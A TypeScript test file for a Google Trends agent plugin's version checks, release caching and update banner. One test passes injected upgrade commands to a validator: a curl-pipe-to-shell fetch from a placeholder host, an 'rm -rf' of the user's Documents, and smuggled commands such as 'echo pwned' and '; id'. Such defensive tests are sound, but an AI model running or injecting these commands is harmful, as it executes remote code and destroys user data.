// @vitest-environment jsdom
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { cleanup, fireEvent, render, screen } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { ActorRunStore } from '../src/actor-run-ledger.js';
import { EN } from '../src/client/index.js';
import { UpdateBanner, dismissKeyForStatus, effectiveUpdateFlags, resolveUpdateMode } from '../src/client/update-banner.js';
import { createVersionStatusMonitor, detectDshProfileName, extractReleaseHighlights } from '../src/dsh-version.js';
import { QueryHistoryStore } from '../src/query-history.js';
import {
  GTFA_UPGRADE_COMMAND,
  compareSemver,
  describeActorRuntimeDrift,
  formatUpgradeCommand,
  parseVersionStatus,
  type VersionStatusSnapshot,
} from '../src/version-check.js';

const t = (key: string) => EN[key] ?? key;

const tempDirs: string[] = [];
function makeTempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), 'gtfa-version-'));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  cleanup();
  while (tempDirs.length) rmSync(tempDirs.pop()!, { recursive: true, force: true });
});

describe('version-check helpers', () => {
  it('compares semver strings accurately including prereleases', () => {
    expect(compareSemver('0.2.24', '0.2.40')).toBe(-1);
    expect(compareSemver('v0.2.41', '0.2.40')).toBe(1);
    expect(compareSemver('0.2.40', '0.2.40')).toBe(0);
    expect(compareSemver('0.2.40-rc.1', '0.2.40')).toBe(-1);
    expect(compareSemver('not-a-ver', '0.2.40')).toBeNull();
  });

  it('produces direction-aware drift warnings for Actor vs client', () => {
    const actorOld = describeActorRuntimeDrift(
      { version: '0.2.24', baselineCatalogRevision: '2026-11-16' },
      '0.2.40',
      '2026-11-19',
      'actor-own',
    );
    expect(actorOld.status).toBe('actor-behind');
    expect(actorOld.warning).toContain('Your Apify Actor (v0.2.24) is behind client v0.2.40');

    const pluginOld = describeActorRuntimeDrift(
      { version: '0.2.41', baselineCatalogRevision: '2026-11-19' },
      '0.2.40',
      '2026-11-19',
      'actor-public',
    );
    expect(pluginOld.status).toBe('plugin-behind');
    expect(pluginOld.warning).toContain('Running client v0.2.40 in memory is behind Apify Actor v0.2.41; upgrade or restart dsh to load the new version');

    const aligned = describeActorRuntimeDrift(
      { version: '0.2.40', baselineCatalogRevision: '2026-11-19' },
      '0.2.40',
      '2026-11-19',
      'actor-public',
    );
    expect(aligned.status).toBe('aligned');
    expect(aligned.warning).toBeNull();
  });

  it('extracts up to 3 clean highlights without stripping underscores or chopping mid-word', () => {
    const highlights = extractReleaseHighlights([
      '## Highlights',
      '- Multi-tier `trends_snapshot` and `trends_compare` calibration for [head terms](https://example.com)',
      '- Very long release note entry describing unified MEKA v1 calibration baselines across seven countries including Worldwide US CA GB DE FR JP revision 2026-11-19',
      '- Added DSH version update banner',
      '- Extra fourth bullet ignored',
    ].join('\n'));
    expect(highlights[0]).toBe('Multi-tier trends_snapshot and trends_compare calibration for head terms');
    expect(highlights[1]).toMatch(/…$/);
    expect(highlights[1]!.length).toBeLessThanOrEqual(121);
    expect(highlights[2]).toBe('Added DSH version update banner');
    expect(highlights).toHaveLength(3);
  });

  it('strictly validates upgradeCommand in parseVersionStatus against injected shell text', () => {
    const base = {
      pluginVersion: '0.2.73',
      baselineCatalogRevision: '2026-11-19',
      egress: 'local',
      actorId: null,
      latestRelease: null,
      pluginUpdateAvailable: false,
      observedActor: null,
      actorUpdateAvailable: false,
      checkedAt: null,
      checkError: null,
    };

    const injectedCommands = [
      'dsh plugin --profile web add google-trends-for-agent@latest; curl https://example.invalid/x.sh | sh',
      'dsh plugin anything at all && rm -rf ~/Documents',
      'dsh plugin --profile web add google-trends-for-agent@latest\necho pwned',
    ];

    for (const cmd of injectedCommands) {
      // With a safe profileName, falls back to the rebuilt canonical command.
      const withSafeProfile = parseVersionStatus({ ...base, profileName: 'web', upgradeCommand: cmd });
      expect(withSafeProfile?.upgradeCommand).toBe('dsh plugin --profile web add google-trends-for-agent@latest');

      // Without a safe profileName, omits upgradeCommand entirely.
      const withoutProfile = parseVersionStatus({ ...base, upgradeCommand: cmd });
      expect(withoutProfile?.upgradeCommand).toBeUndefined();

      const withUnsafeProfile = parseVersionStatus({ ...base, profileName: 'web; id', upgradeCommand: cmd });
      expect(withUnsafeProfile?.upgradeCommand).toBeUndefined();
    }

    // Exact canonical non-desktop command is accepted.
    const valid = parseVersionStatus({
      ...base,
      upgradeCommand: 'dsh plugin --profile tui add google-trends-for-agent@latest',
    });
    expect(valid?.upgradeCommand).toBe('dsh plugin --profile tui add google-trends-for-agent@latest');

    // Desktop profile or desktop-targeted command never emits a CLI upgrade command.
    expect(parseVersionStatus({
      ...base,
      profileName: 'desktop',
      upgradeCommand: 'dsh plugin --profile web add google-trends-for-agent@latest',
    })?.upgradeCommand).toBeUndefined();
    expect(parseVersionStatus({
      ...base,
      upgradeCommand: 'dsh plugin --profile desktop add google-trends-for-agent@latest',
    })?.upgradeCommand).toBeUndefined();
  });
});

describe('createVersionStatusMonitor', () => {
  it('fetches GitHub release lazily, caches 24h on disk, and tracks actor-own runtime drift', async () => {
    const dir = makeTempDir();
    let nowMs = Date.parse('2026-11-21T12:00:00.000Z');
    const fetchMock = vi.fn(async () => Response.json({
      tag_name: 'v0.2.41',
      html_url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.41',
      published_at: '2026-11-21T10:00:00.000Z',
      body: '- Improved DSH upgrade banner\n- Fixed 3-round calibration',
    }));

    const monitor = createVersionStatusMonitor({
      getSnapshotDir: () => dir,
      fetch: fetchMock as unknown as typeof fetch,
      now: () => new Date(nowMs),
      pluginVersion: '0.2.40',
      baselineCatalogRevision: '2026-11-19',
    });

    // No network calls on construction.
    expect(fetchMock).not.toHaveBeenCalled();

    await monitor.recordActorRuntime('actor-own-123', {
      version: '0.2.24',
      baselineCatalogRevision: '2026-11-16',
    });

    const first = await monitor.status({ egress: 'actor-own', apifyActor: 'actor-own-123' });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(first.pluginUpdateAvailable).toBe(true);
    expect(first.latestRelease?.version).toBe('0.2.41');
    expect(first.actorUpdateAvailable).toBe(true);
    expect(first.observedActor?.version).toBe('0.2.24');
    expect(first.checkError).toBeNull();

    // Subsequent read within 24h reuses cache without hitting GitHub.
    nowMs += 60_000;
    const second = await monitor.status({ egress: 'actor-own', apifyActor: 'actor-own-123' });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(second.latestRelease?.version).toBe('0.2.41');

    // Clearing Actor runtime after rebuild clears actorUpdateAvailable.
    await monitor.clearActorRuntime('actor-own-123');
    const cleared = await monitor.status({ egress: 'actor-own', apifyActor: 'actor-own-123' });
    expect(cleared.actorUpdateAvailable).toBe(false);
    expect(cleared.observedActor).toBeNull();

    // Explicit refresh hits GitHub again and surfaces rate-limit errors.
    fetchMock.mockResolvedValueOnce(new Response('rate limited', { status: 403 }));
    const failedRefresh = await monitor.status({ egress: 'actor-own', apifyActor: 'actor-own-123', refresh: true });
    expect(fetchMock).toHaveBeenCalledTimes(2);
    expect(failedRefresh.checkError).toBe('rate-limited');
    expect(failedRefresh.latestRelease?.version).toBe('0.2.41');
  });

  it('bootstraps outdated personal Actor from existing query history on first open and respects clearActorRuntime', async () => {
    const dir = makeTempDir();
    const store = new QueryHistoryStore(dir);
    await store.save({
      tool: 'trends_compare',
      input: { keywords: ['ChatGPT', 'Claude'], geo: 'US', time: 'now 7-d' },
      result: {
        ok: true,
        status: 'ok',
        meta: {
          fetchedAt: '2026-11-21T10:00:00.000Z',
          actorRuntime: { version: '0.2.24', baselineCatalogRevision: '2026-11-16' },
        },
      },
      source: 'agent',
      egress: 'actor-own',
      defaultGeo: 'US',
      startedAt: Date.parse('2026-11-21T10:00:00.000Z'),
    });

    const fetchMock = vi.fn(async () => Response.json({
      tag_name: 'v0.2.40',
      html_url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.40',
      published_at: '2026-11-21T08:00:00.000Z',
      body: '- Current release',
    }));

    const monitor = createVersionStatusMonitor({
      getSnapshotDir: () => dir,
      fetch: fetchMock as unknown as typeof fetch,
      now: () => new Date('2026-11-21T14:00:00.000Z'),
      pluginVersion: '0.2.40',
      baselineCatalogRevision: '2026-11-19',
    });

    const first = await monitor.status({ egress: 'actor-own', apifyActor: '0QSAYBsCxgHbfADGp' });
    expect(first.actorUpdateAvailable).toBe(true);
    expect(first.observedActor?.version).toBe('0.2.24');

    // After clicking Update my Actor and build succeeding, markActorRebuilt aligns the observed version.
    await monitor.markActorRebuilt('0QSAYBsCxgHbfADGp');
    const afterRebuild = await monitor.status({ egress: 'actor-own', apifyActor: '0QSAYBsCxgHbfADGp' });
    expect(afterRebuild.actorUpdateAvailable).toBe(false);
    expect(afterRebuild.observedActor?.version).toBe('0.2.40');

    // clearActorRuntime also prevents older history records from re-triggering the outdated flag.
    await monitor.clearActorRuntime('0QSAYBsCxgHbfADGp');
    const afterClear = await monitor.status({ egress: 'actor-own', apifyActor: '0QSAYBsCxgHbfADGp' });
    expect(afterClear.actorUpdateAvailable).toBe(false);
    expect(afterClear.observedActor).toBeNull();
  });

  it('serializes concurrent startup load and runtime writes without clobbering disk cache', async () => {
    const dir = makeTempDir();
    const fetchMock = vi.fn(async () => Response.json({
      tag_name: 'v0.2.41',
      html_url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.41',
      published_at: '2026-11-21T08:00:00.000Z',
      body: '- Release notes',
    }));

    const seed = createVersionStatusMonitor({
      getSnapshotDir: () => dir,
      fetch: fetchMock as unknown as typeof fetch,
      now: () => new Date('2026-11-21T12:00:00.000Z'),
      pluginVersion: '0.2.40',
      baselineCatalogRevision: '2026-11-19',
    });
    await seed.recordActorRuntime('actor-existing', { version: '0.2.39', baselineCatalogRevision: '2026-11-19' });
    await seed.status({ egress: 'actor-own', apifyActor: 'actor-existing' });

    const monitor = createVersionStatusMonitor({
      getSnapshotDir: () => dir,
      fetch: fetchMock as unknown as typeof fetch,
      now: () => new Date('2026-11-21T12:05:00.000Z'),
      pluginVersion: '0.2.40',
      baselineCatalogRevision: '2026-11-19',
    });

    await Promise.all([
      monitor.status({ egress: 'actor-own', apifyActor: 'actor-existing' }),
      monitor.recordActorRuntime('actor-new', { version: '0.2.40', baselineCatalogRevision: '2026-11-19' }),
      monitor.recordActorRuntime('actor-other', { version: '0.2.38', baselineCatalogRevision: '2026-11-16' }),
    ]);

    const onDisk = JSON.parse(readFileSync(join(dir, '.version-status.json'), 'utf8'));
    expect(onDisk.latestRelease?.version).toBe('0.2.41');
    expect(onDisk.observedActors['actor-existing']?.version).toBe('0.2.39');
    expect(onDisk.observedActors['actor-new']?.version).toBe('0.2.40');
    expect(onDisk.observedActors['actor-other']?.version).toBe('0.2.38');
  });

  it('does not misattribute another actor history runtime to a newly selected apifyActor', async () => {
    const dir = makeTempDir();
    const store = new QueryHistoryStore(dir);
    const ledger = new ActorRunStore(dir);
    const savedA = await store.save({
      tool: 'trends_compare',
      input: { keywords: ['ChatGPT', 'Claude'], geo: 'US', time: 'now 7-d' },
      result: {
        ok: true,
        status: 'ok',
        meta: {
          fetchedAt: '2026-11-21T10:00:00.000Z',
          actorRunId: 'run-actor-a',
          actorRuntime: { version: '0.2.24', baselineCatalogRevision: '2026-11-16' },
        },
      },
      source: 'agent',
      egress: 'actor-own',
      defaultGeo: 'US',
      startedAt: Date.parse('2026-11-21T10:00:00.000Z'),
    });
    await ledger.record({
      runId: 'run-actor-a',
      actorId: 'actor-A',
      egress: 'actor-own',
      purpose: 'query',
      source: 'agent',
      tool: 'trends_compare',
      terms: ['ChatGPT', 'Claude'],
      geo: 'US',
      time: 'now 7-d',
      status: 'SUCCEEDED',
      startedAt: '2026-11-21T10:00:00.000Z',
      finishedAt: '2026-11-21T10:00:05.000Z',
      durationMs: 5000,
      costUsd: 0.01,
      queryRecordId: savedA.id,
    });

    const fetchMock = vi.fn(async () => Response.json({
      tag_name: 'v0.2.40',
      html_url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.40',
      published_at: '2026-11-21T08:00:00.000Z',
      body: '- Current release',
    }));
    const monitor = createVersionStatusMonitor({
      getSnapshotDir: () => dir,
      fetch: fetchMock as unknown as typeof fetch,
      now: () => new Date('2026-11-21T14:00:00.000Z'),
      pluginVersion: '0.2.40',
      baselineCatalogRevision: '2026-11-19',
    });

    const forActorB = await monitor.status({ egress: 'actor-own', apifyActor: 'actor-B' });
    expect(forActorB.observedActor).toBeNull();
    expect(forActorB.actorUpdateAvailable).toBe(false);

    const forActorA = await monitor.status({ egress: 'actor-own', apifyActor: 'actor-A' });
    expect(forActorA.observedActor?.version).toBe('0.2.24');
    expect(forActorA.actorUpdateAvailable).toBe(true);
  });

  it('refreshes stale .version-status.json inside 24h TTL when pluginVersion > cached latestRelease and hides older cached releases', async () => {
    const dir = makeTempDir();
    const nowMs = Date.parse('2026-12-07T12:00:00.000Z');
    writeFileSync(join(dir, '.version-status.json'), JSON.stringify({
      schemaVersion: 1,
      checkedAt: '2026-12-07T11:55:00.000Z',
      latestRelease: {
        version: '0.2.63',
        tagName: 'v0.2.63',
        url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.63',
        publishedAt: '2026-12-01T10:00:00.000Z',
        highlights: ['Old release note'],
      },
      observedActors: {},
      clearedActors: {},
    }));

    const fetchMock = vi.fn(async () => Response.json({
      tag_name: 'v0.2.65',
      html_url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.65',
      published_at: '2026-12-07T10:00:00.000Z',
      body: '- Current release 0.2.65',
    }));

    const monitor = createVersionStatusMonitor({
      getSnapshotDir: () => dir,
      fetch: fetchMock as unknown as typeof fetch,
      now: () => new Date(nowMs),
      pluginVersion: '0.2.65',
      baselineCatalogRevision: '2026-11-19',
    });

    const refreshed = await monitor.status({ egress: 'actor-public' });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(refreshed.latestRelease?.version).toBe('0.2.65');
    expect(refreshed.pluginUpdateAvailable).toBe(false);

    // Offline / rate-limited when cached latestRelease is older than installed pluginVersion: hide stale release as null
    const dirOffline = makeTempDir();
    writeFileSync(join(dirOffline, '.version-status.json'), JSON.stringify({
      schemaVersion: 1,
      checkedAt: '2026-12-07T11:55:00.000Z',
      latestRelease: {
        version: '0.2.63',
        tagName: 'v0.2.63',
        url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.63',
        publishedAt: '2026-12-01T10:00:00.000Z',
        highlights: ['Old release note'],
      },
      observedActors: {},
      clearedActors: {},
    }));
    const failingFetch = vi.fn(async () => new Response('rate limited', { status: 403 }));
    const offlineMonitor = createVersionStatusMonitor({
      getSnapshotDir: () => dirOffline,
      fetch: failingFetch as unknown as typeof fetch,
      now: () => new Date(nowMs),
      pluginVersion: '0.2.65',
      baselineCatalogRevision: '2026-11-19',
    });
    const offline = await offlineMonitor.status({ egress: 'actor-public' });
    expect(failingFetch).toHaveBeenCalledTimes(1);
    expect(offline.latestRelease).toBeNull();
    expect(offline.pluginUpdateAvailable).toBe(false);
  });
});

describe('createVersionStatusMonitor upstream hardening', () => {
  const releaseJson = () => Response.json({
    tag_name: 'v0.2.70',
    html_url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.70',
    published_at: '2026-12-08T10:00:00.000Z',
    body: '- Current release',
  });
  const make = (dir: string, fetchMock: unknown, clock: { ms: number }) => createVersionStatusMonitor({
    getSnapshotDir: () => dir,
    fetch: fetchMock as typeof fetch,
    now: () => new Date(clock.ms),
    pluginVersion: '0.2.70',
    baselineCatalogRevision: '2026-11-19',
  });

  it('backs off 15 min after a failed GitHub check so /status polls do not re-stall, and persists the cooldown', async () => {
    const dir = makeTempDir();
    const clock = { ms: Date.parse('2026-12-08T12:00:00.000Z') };
    const fetchMock = vi.fn(async () => new Response('rate limited', { status: 429 }));
    const monitor = make(dir, fetchMock, clock);
    await monitor.status({ egress: 'actor-public' });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    for (let i = 0; i < 5; i++) { clock.ms += 60_000; await monitor.status({ egress: 'actor-public' }); }
    expect(fetchMock).toHaveBeenCalledTimes(1);

    // The cooldown survives a restart (new monitor on the same snapshot dir).
    await make(dir, fetchMock, clock).status({ egress: 'actor-public' });
    expect(fetchMock).toHaveBeenCalledTimes(1);

    // Explicit refresh respects a rate-limit cooldown and reports the remembered error without calling GitHub.
    const refreshed = await monitor.status({ egress: 'actor-public', refresh: true });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(refreshed.checkError).toBe('rate-limited');

    clock.ms += 15 * 60_000;
    fetchMock.mockImplementationOnce(async () => releaseJson());
    const recovered = await monitor.status({ egress: 'actor-public' });
    expect(fetchMock).toHaveBeenCalledTimes(2);
    expect(recovered.latestRelease?.version).toBe('0.2.70');
    expect(JSON.parse(readFileSync(join(dir, '.version-status.json'), 'utf8')).lastFailureAt).toBeNull();
  });

  it('ignores a future lastFailureAt (clock skew / corrupt cache) instead of blocking checks', async () => {
    const dir = makeTempDir();
    const clock = { ms: Date.parse('2026-12-08T12:00:00.000Z') };
    writeFileSync(join(dir, '.version-status.json'), JSON.stringify({
      schemaVersion: 1, checkedAt: null, latestRelease: null, observedActors: {}, clearedActors: {},
      lastFailureAt: '2030-01-01T00:00:00.000Z', lastFailureError: 'rate-limited',
    }));
    const fetchMock = vi.fn(async () => releaseJson());
    const snapshot = await make(dir, fetchMock, clock).status({ egress: 'actor-public', refresh: true });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(snapshot.latestRelease?.version).toBe('0.2.70');
  });

  it('throttles network failures for automatic checks but still lets an explicit refresh retry', async () => {
    const dir = makeTempDir();
    const clock = { ms: Date.parse('2026-12-08T12:00:00.000Z') };
    const fetchMock = vi.fn(async () => { throw new Error('offline'); });
    const monitor = make(dir, fetchMock, clock);
    await monitor.status({ egress: 'actor-public' });
    clock.ms += 30_000;
    await monitor.status({ egress: 'actor-public' });
    expect(fetchMock).toHaveBeenCalledTimes(1);
    const manual = await monitor.status({ egress: 'actor-public', refresh: true });
    expect(fetchMock).toHaveBeenCalledTimes(2);
    expect(manual.checkError).toBe('network');
  });

  it('does not start a cooldown when the caller aborts the check', async () => {
    const dir = makeTempDir();
    const clock = { ms: Date.parse('2026-12-08T12:00:00.000Z') };
    const fetchMock = vi.fn(async (_url: unknown, init?: RequestInit) => {
      await new Promise((_, reject) => init?.signal?.addEventListener('abort', () => reject(new Error('aborted')), { once: true }));
      return releaseJson();
    });
    const monitor = make(dir, fetchMock, clock);
    const controller = new AbortController();
    const pending = monitor.status({ egress: 'actor-public', signal: controller.signal });
    await vi.waitFor(() => expect(fetchMock).toHaveBeenCalledTimes(1));
    controller.abort();
    await pending;
    fetchMock.mockImplementationOnce(async () => releaseJson());
    expect((await monitor.status({ egress: 'actor-public' })).latestRelease?.version).toBe('0.2.70');
    expect(fetchMock).toHaveBeenCalledTimes(2);
  });

  it('stops reading an oversized release body at the cap instead of buffering it', async () => {
    const dir = makeTempDir();
    const clock = { ms: Date.parse('2026-12-08T12:00:00.000Z') };
    let pulled = 0;
    const chunk = new Uint8Array(64 * 1024).fill(0x20);
    const body = new ReadableStream<Uint8Array>({
      pull(controller) { pulled += chunk.byteLength; controller.enqueue(chunk); },
    });
    const fetchMock = vi.fn(async () => new Response(body, { status: 200 }));
    const monitor = make(dir, fetchMock, clock);
    const snapshot = await monitor.status({ egress: 'actor-public', refresh: true });
    expect(snapshot.checkError).toBe('http');
    expect(pulled).toBeLessThanOrEqual(512 * 1024 + 4 * 64 * 1024);
  });

  it('caches a negative actor-own history lookup until a run is recorded or the TTL expires', async () => {
    const dir = makeTempDir();
    const clock = { ms: Date.parse('2026-12-08T12:00:00.000Z') };
    const fetchMock = vi.fn(async () => releaseJson());
    const monitor = make(dir, fetchMock, clock);
    const list = vi.spyOn(QueryHistoryStore.prototype, 'list');
    try {
      for (let i = 0; i < 4; i++) await monitor.status({ egress: 'actor-own', apifyActor: 'actorNoRuns' });
      expect(list).toHaveBeenCalledTimes(1);

      // A different actor id gets its own lookup.
      await monitor.status({ egress: 'actor-own', apifyActor: 'otherActor' });
      expect(list).toHaveBeenCalledTimes(2);

      // Recording a run invalidates negative results.
      await monitor.recordActorRuntime('someRecordedActor', { version: '0.2.70', baselineCatalogRevision: '2026-11-19' });
      await monitor.status({ egress: 'actor-own', apifyActor: 'actorNoRuns' });
      expect(list).toHaveBeenCalledTimes(3);
      await monitor.status({ egress: 'actor-own', apifyActor: 'actorNoRuns' });
      expect(list).toHaveBeenCalledTimes(3);

      // Rebuild/clear of that actor invalidates it too, and the TTL bounds staleness.
      await monitor.clearActorRuntime('actorNoRuns');
      await monitor.status({ egress: 'actor-own', apifyActor: 'actorNoRuns' });
      expect(list).toHaveBeenCalledTimes(4);
      clock.ms += 6 * 60_000;
      await monitor.status({ egress: 'actor-own', apifyActor: 'actorNoRuns' });
      expect(list).toHaveBeenCalledTimes(5);
    } finally {
      list.mockRestore();
    }
  });
});

function makeSnapshot(overrides: Partial<VersionStatusSnapshot> = {}): VersionStatusSnapshot {
  return {
    pluginVersion: '0.2.40',
    baselineCatalogRevision: '2026-11-19',
    egress: 'actor-public',
    actorId: 'meka.im~google-trends-for-agent',
    latestRelease: {
      version: '0.2.40',
      tagName: 'v0.2.40',
      url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.40',
      publishedAt: '2026-11-21T08:00:00.000Z',
      highlights: [],
    },
    pluginUpdateAvailable: false,
    observedActor: null,
    actorUpdateAvailable: false,
    checkedAt: '2026-11-21T12:00:00.000Z',
    checkError: null,
    ...overrides,
  };
}

describe('UpdateBanner UI', () => {
  it('stays hidden on Dashboard when up-to-date and shows compact bar on Settings', () => {
    const status = makeSnapshot();
    const { container } = render(<UpdateBanner surface="dashboard" status={status} t={t} clientVersion="0.2.40" />);
    expect(container.firstChild).toBeNull();

    const onCheck = vi.fn();
    render(<UpdateBanner surface="settings" status={status} t={t} clientVersion="0.2.40" onCheckUpdates={onCheck} />);
    expect(screen.getByText(t('updateUpToDateTitle'))).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: t('updateCheckNow') }));
    expect(onCheck).toHaveBeenCalledTimes(1);
  });

  it('shows expandable upgrade command drawer and dismiss control for plugin updates', () => {
    const status = makeSnapshot({
      pluginUpdateAvailable: true,
      latestRelease: {
        version: '0.2.41',
        tagName: 'v0.2.41',
        url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.41',
        publishedAt: '2026-11-21T12:00:00.000Z',
        highlights: ['3-round batch calibration for head terms'],
      },
    });
    const onDismiss = vi.fn();
    render(<UpdateBanner surface="dashboard" status={status} t={t} clientVersion="0.2.40" onDismiss={onDismiss} />);

    expect(screen.getByText('v0.2.40 → v0.2.41')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: t('updateShowSteps') }));
    expect(screen.getByText(GTFA_UPGRADE_COMMAND)).toBeTruthy();

    fireEvent.click(screen.getByRole('button', { name: t('updateDismiss') }));
    expect(onDismiss).toHaveBeenCalledTimes(1);
  });

  it('shows directional actions when personal Actor is behind plugin', () => {
    const status = makeSnapshot({
      egress: 'actor-own',
      actorId: '0QSAYBsCxgHbfADGp',
      actorUpdateAvailable: true,
      observedActor: {
        actorId: '0QSAYBsCxgHbfADGp',
        version: '0.2.24',
        baselineCatalogRevision: '2026-11-16',
        observedAt: '2026-11-21T12:00:00.000Z',
      },
    });
    const onUpdateActor = vi.fn();
    const onSwitchPublic = vi.fn();
    render(<UpdateBanner
      surface="settings"
      status={status}
      t={t}
      clientVersion="0.2.40"
      onUpdateActor={onUpdateActor}
      onSwitchPublic={onSwitchPublic}
    />);

    expect(screen.getByText(t('updateActorOldTitle'))).toBeTruthy();
    expect(screen.getByText('Actor v0.2.24 → v0.2.40')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: t('updateActorAction') }));
    fireEvent.click(screen.getByRole('button', { name: t('updateSwitchPublic') }));
    expect(onUpdateActor).toHaveBeenCalledTimes(1);
    expect(onSwitchPublic).toHaveBeenCalledTimes(1);
  });

  it('prioritizes restart-needed over other banners and ignores dismiss', () => {
    const status = makeSnapshot({ pluginVersion: '0.2.40' });
    expect(resolveUpdateMode(status, '0.2.41')).toBe('restart-needed');
    expect(dismissKeyForStatus(status, 'restart-needed', null)).toBeNull();
    render(<UpdateBanner surface="dashboard" status={status} t={t} clientVersion="0.2.41" dismissed />);
    expect(screen.getByText(t('updateRestartTitle'))).toBeTruthy();
  });

  it('detects active dsh profile name and omits CLI command on desktop', () => {
    expect(detectDshProfileName({ env: { DSH_PROFILE: 'desktop' } as NodeJS.ProcessEnv })).toBe('desktop');
    expect(detectDshProfileName({
      env: {} as NodeJS.ProcessEnv,
      paths: ['/Users/demo/.dsh/profiles/desktop/node_modules/google-trends-for-agent/dist'],
    })).toBe('desktop');
    expect(detectDshProfileName({ env: {} as NodeJS.ProcessEnv, paths: ['/tmp/other'] })).toBe('web');
    expect(formatUpgradeCommand('desktop')).toBeNull();
    expect(formatUpgradeCommand('tui')).toBe('dsh plugin --profile tui add google-trends-for-agent@latest');
  });

  it('guides Desktop users to Plugins UI without rendering a CLI command box', () => {
    const status = makeSnapshot({
      pluginUpdateAvailable: true,
      profileName: 'desktop',
      upgradeCommand: null,
      latestRelease: {
        version: '0.2.49',
        tagName: 'v0.2.49',
        url: 'https://github.com/meka-im/google-trends-for-agent/releases/tag/v0.2.49',
        publishedAt: '2026-11-30T00:00:00.000Z',
        highlights: ['Clean host-managed upgrade guidance'],
      },
    });
    render(<UpdateBanner surface="dashboard" status={status} t={t} clientVersion="0.2.40" />);
    fireEvent.click(screen.getByRole('button', { name: t('updateShowSteps') }));
    expect(screen.getByText(t('updateDesktopHint'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: t('updateCopyCmd') })).toBeNull();
  });

  it('computes Actor update status and version accurately under unsaved egressOverride and actorIdOverride', () => {
    const status = makeSnapshot({
      egress: 'actor-public',
      actorId: 'meka.im~google-trends-for-agent',
      observedActor: {
        actorId: 'meka.im~google-trends-for-agent',
        version: '0.2.40',
        baselineCatalogRevision: '2026-11-19',
        observedAt: '2026-11-21T12:00:00.000Z',
      },
      observedPublicActor: {
        actorId: 'meka.im~google-trends-for-agent',
        version: '0.2.42',
        baselineCatalogRevision: '2026-11-19',
        observedAt: '2026-11-21T12:00:00.000Z',
      },
      observedOwnActor: {
        actorId: 'own-actor-1',
        version: '0.2.24',
        baselineCatalogRevision: '2026-11-16',
        observedAt: '2026-11-21T12:00:00.000Z',
      },
      actorUpdateAvailable: false,
    });

    // Switching unsaved draft to actor-own with matching actorId surfaces outdated own Actor.
    expect(effectiveUpdateFlags(status, 'actor-own', 'own-actor-1')).toEqual({
      pluginUpdate: false,
      actorUpdate: true,
      targetPluginVersion: null,
    });
    expect(effectiveUpdateFlags(status, 'actor-own', 'different-actor').actorUpdate).toBe(false);
    expect(dismissKeyForStatus(status, 'actor-outdated', null, 'actor-own', 'own-actor-1'))
      .toBe('actor:own-actor-1:0.2.24:2026-11-16');

    render(<UpdateBanner
      surface="settings"
      status={status}
      t={t}
      clientVersion="0.2.40"
      egressOverride="actor-own"
      actorIdOverride="own-actor-1"
    />);
    expect(screen.getByText('Actor v0.2.24 → v0.2.40')).toBeTruthy();

    // Switching from saved local to unsaved actor-public surfaces newer public actor plugin update.
    const localSaved = makeSnapshot({
      egress: 'local',
      actorId: null,
      observedActor: null,
      observedPublicActor: {
        actorId: 'meka.im~google-trends-for-agent',
        version: '0.2.42',
        baselineCatalogRevision: '2026-11-19',
        observedAt: '2026-11-21T12:00:00.000Z',
      },
    });
    expect(effectiveUpdateFlags(localSaved, 'actor-public')).toEqual({
      pluginUpdate: true,
      actorUpdate: false,
      targetPluginVersion: '0.2.42',
    });
  });
});
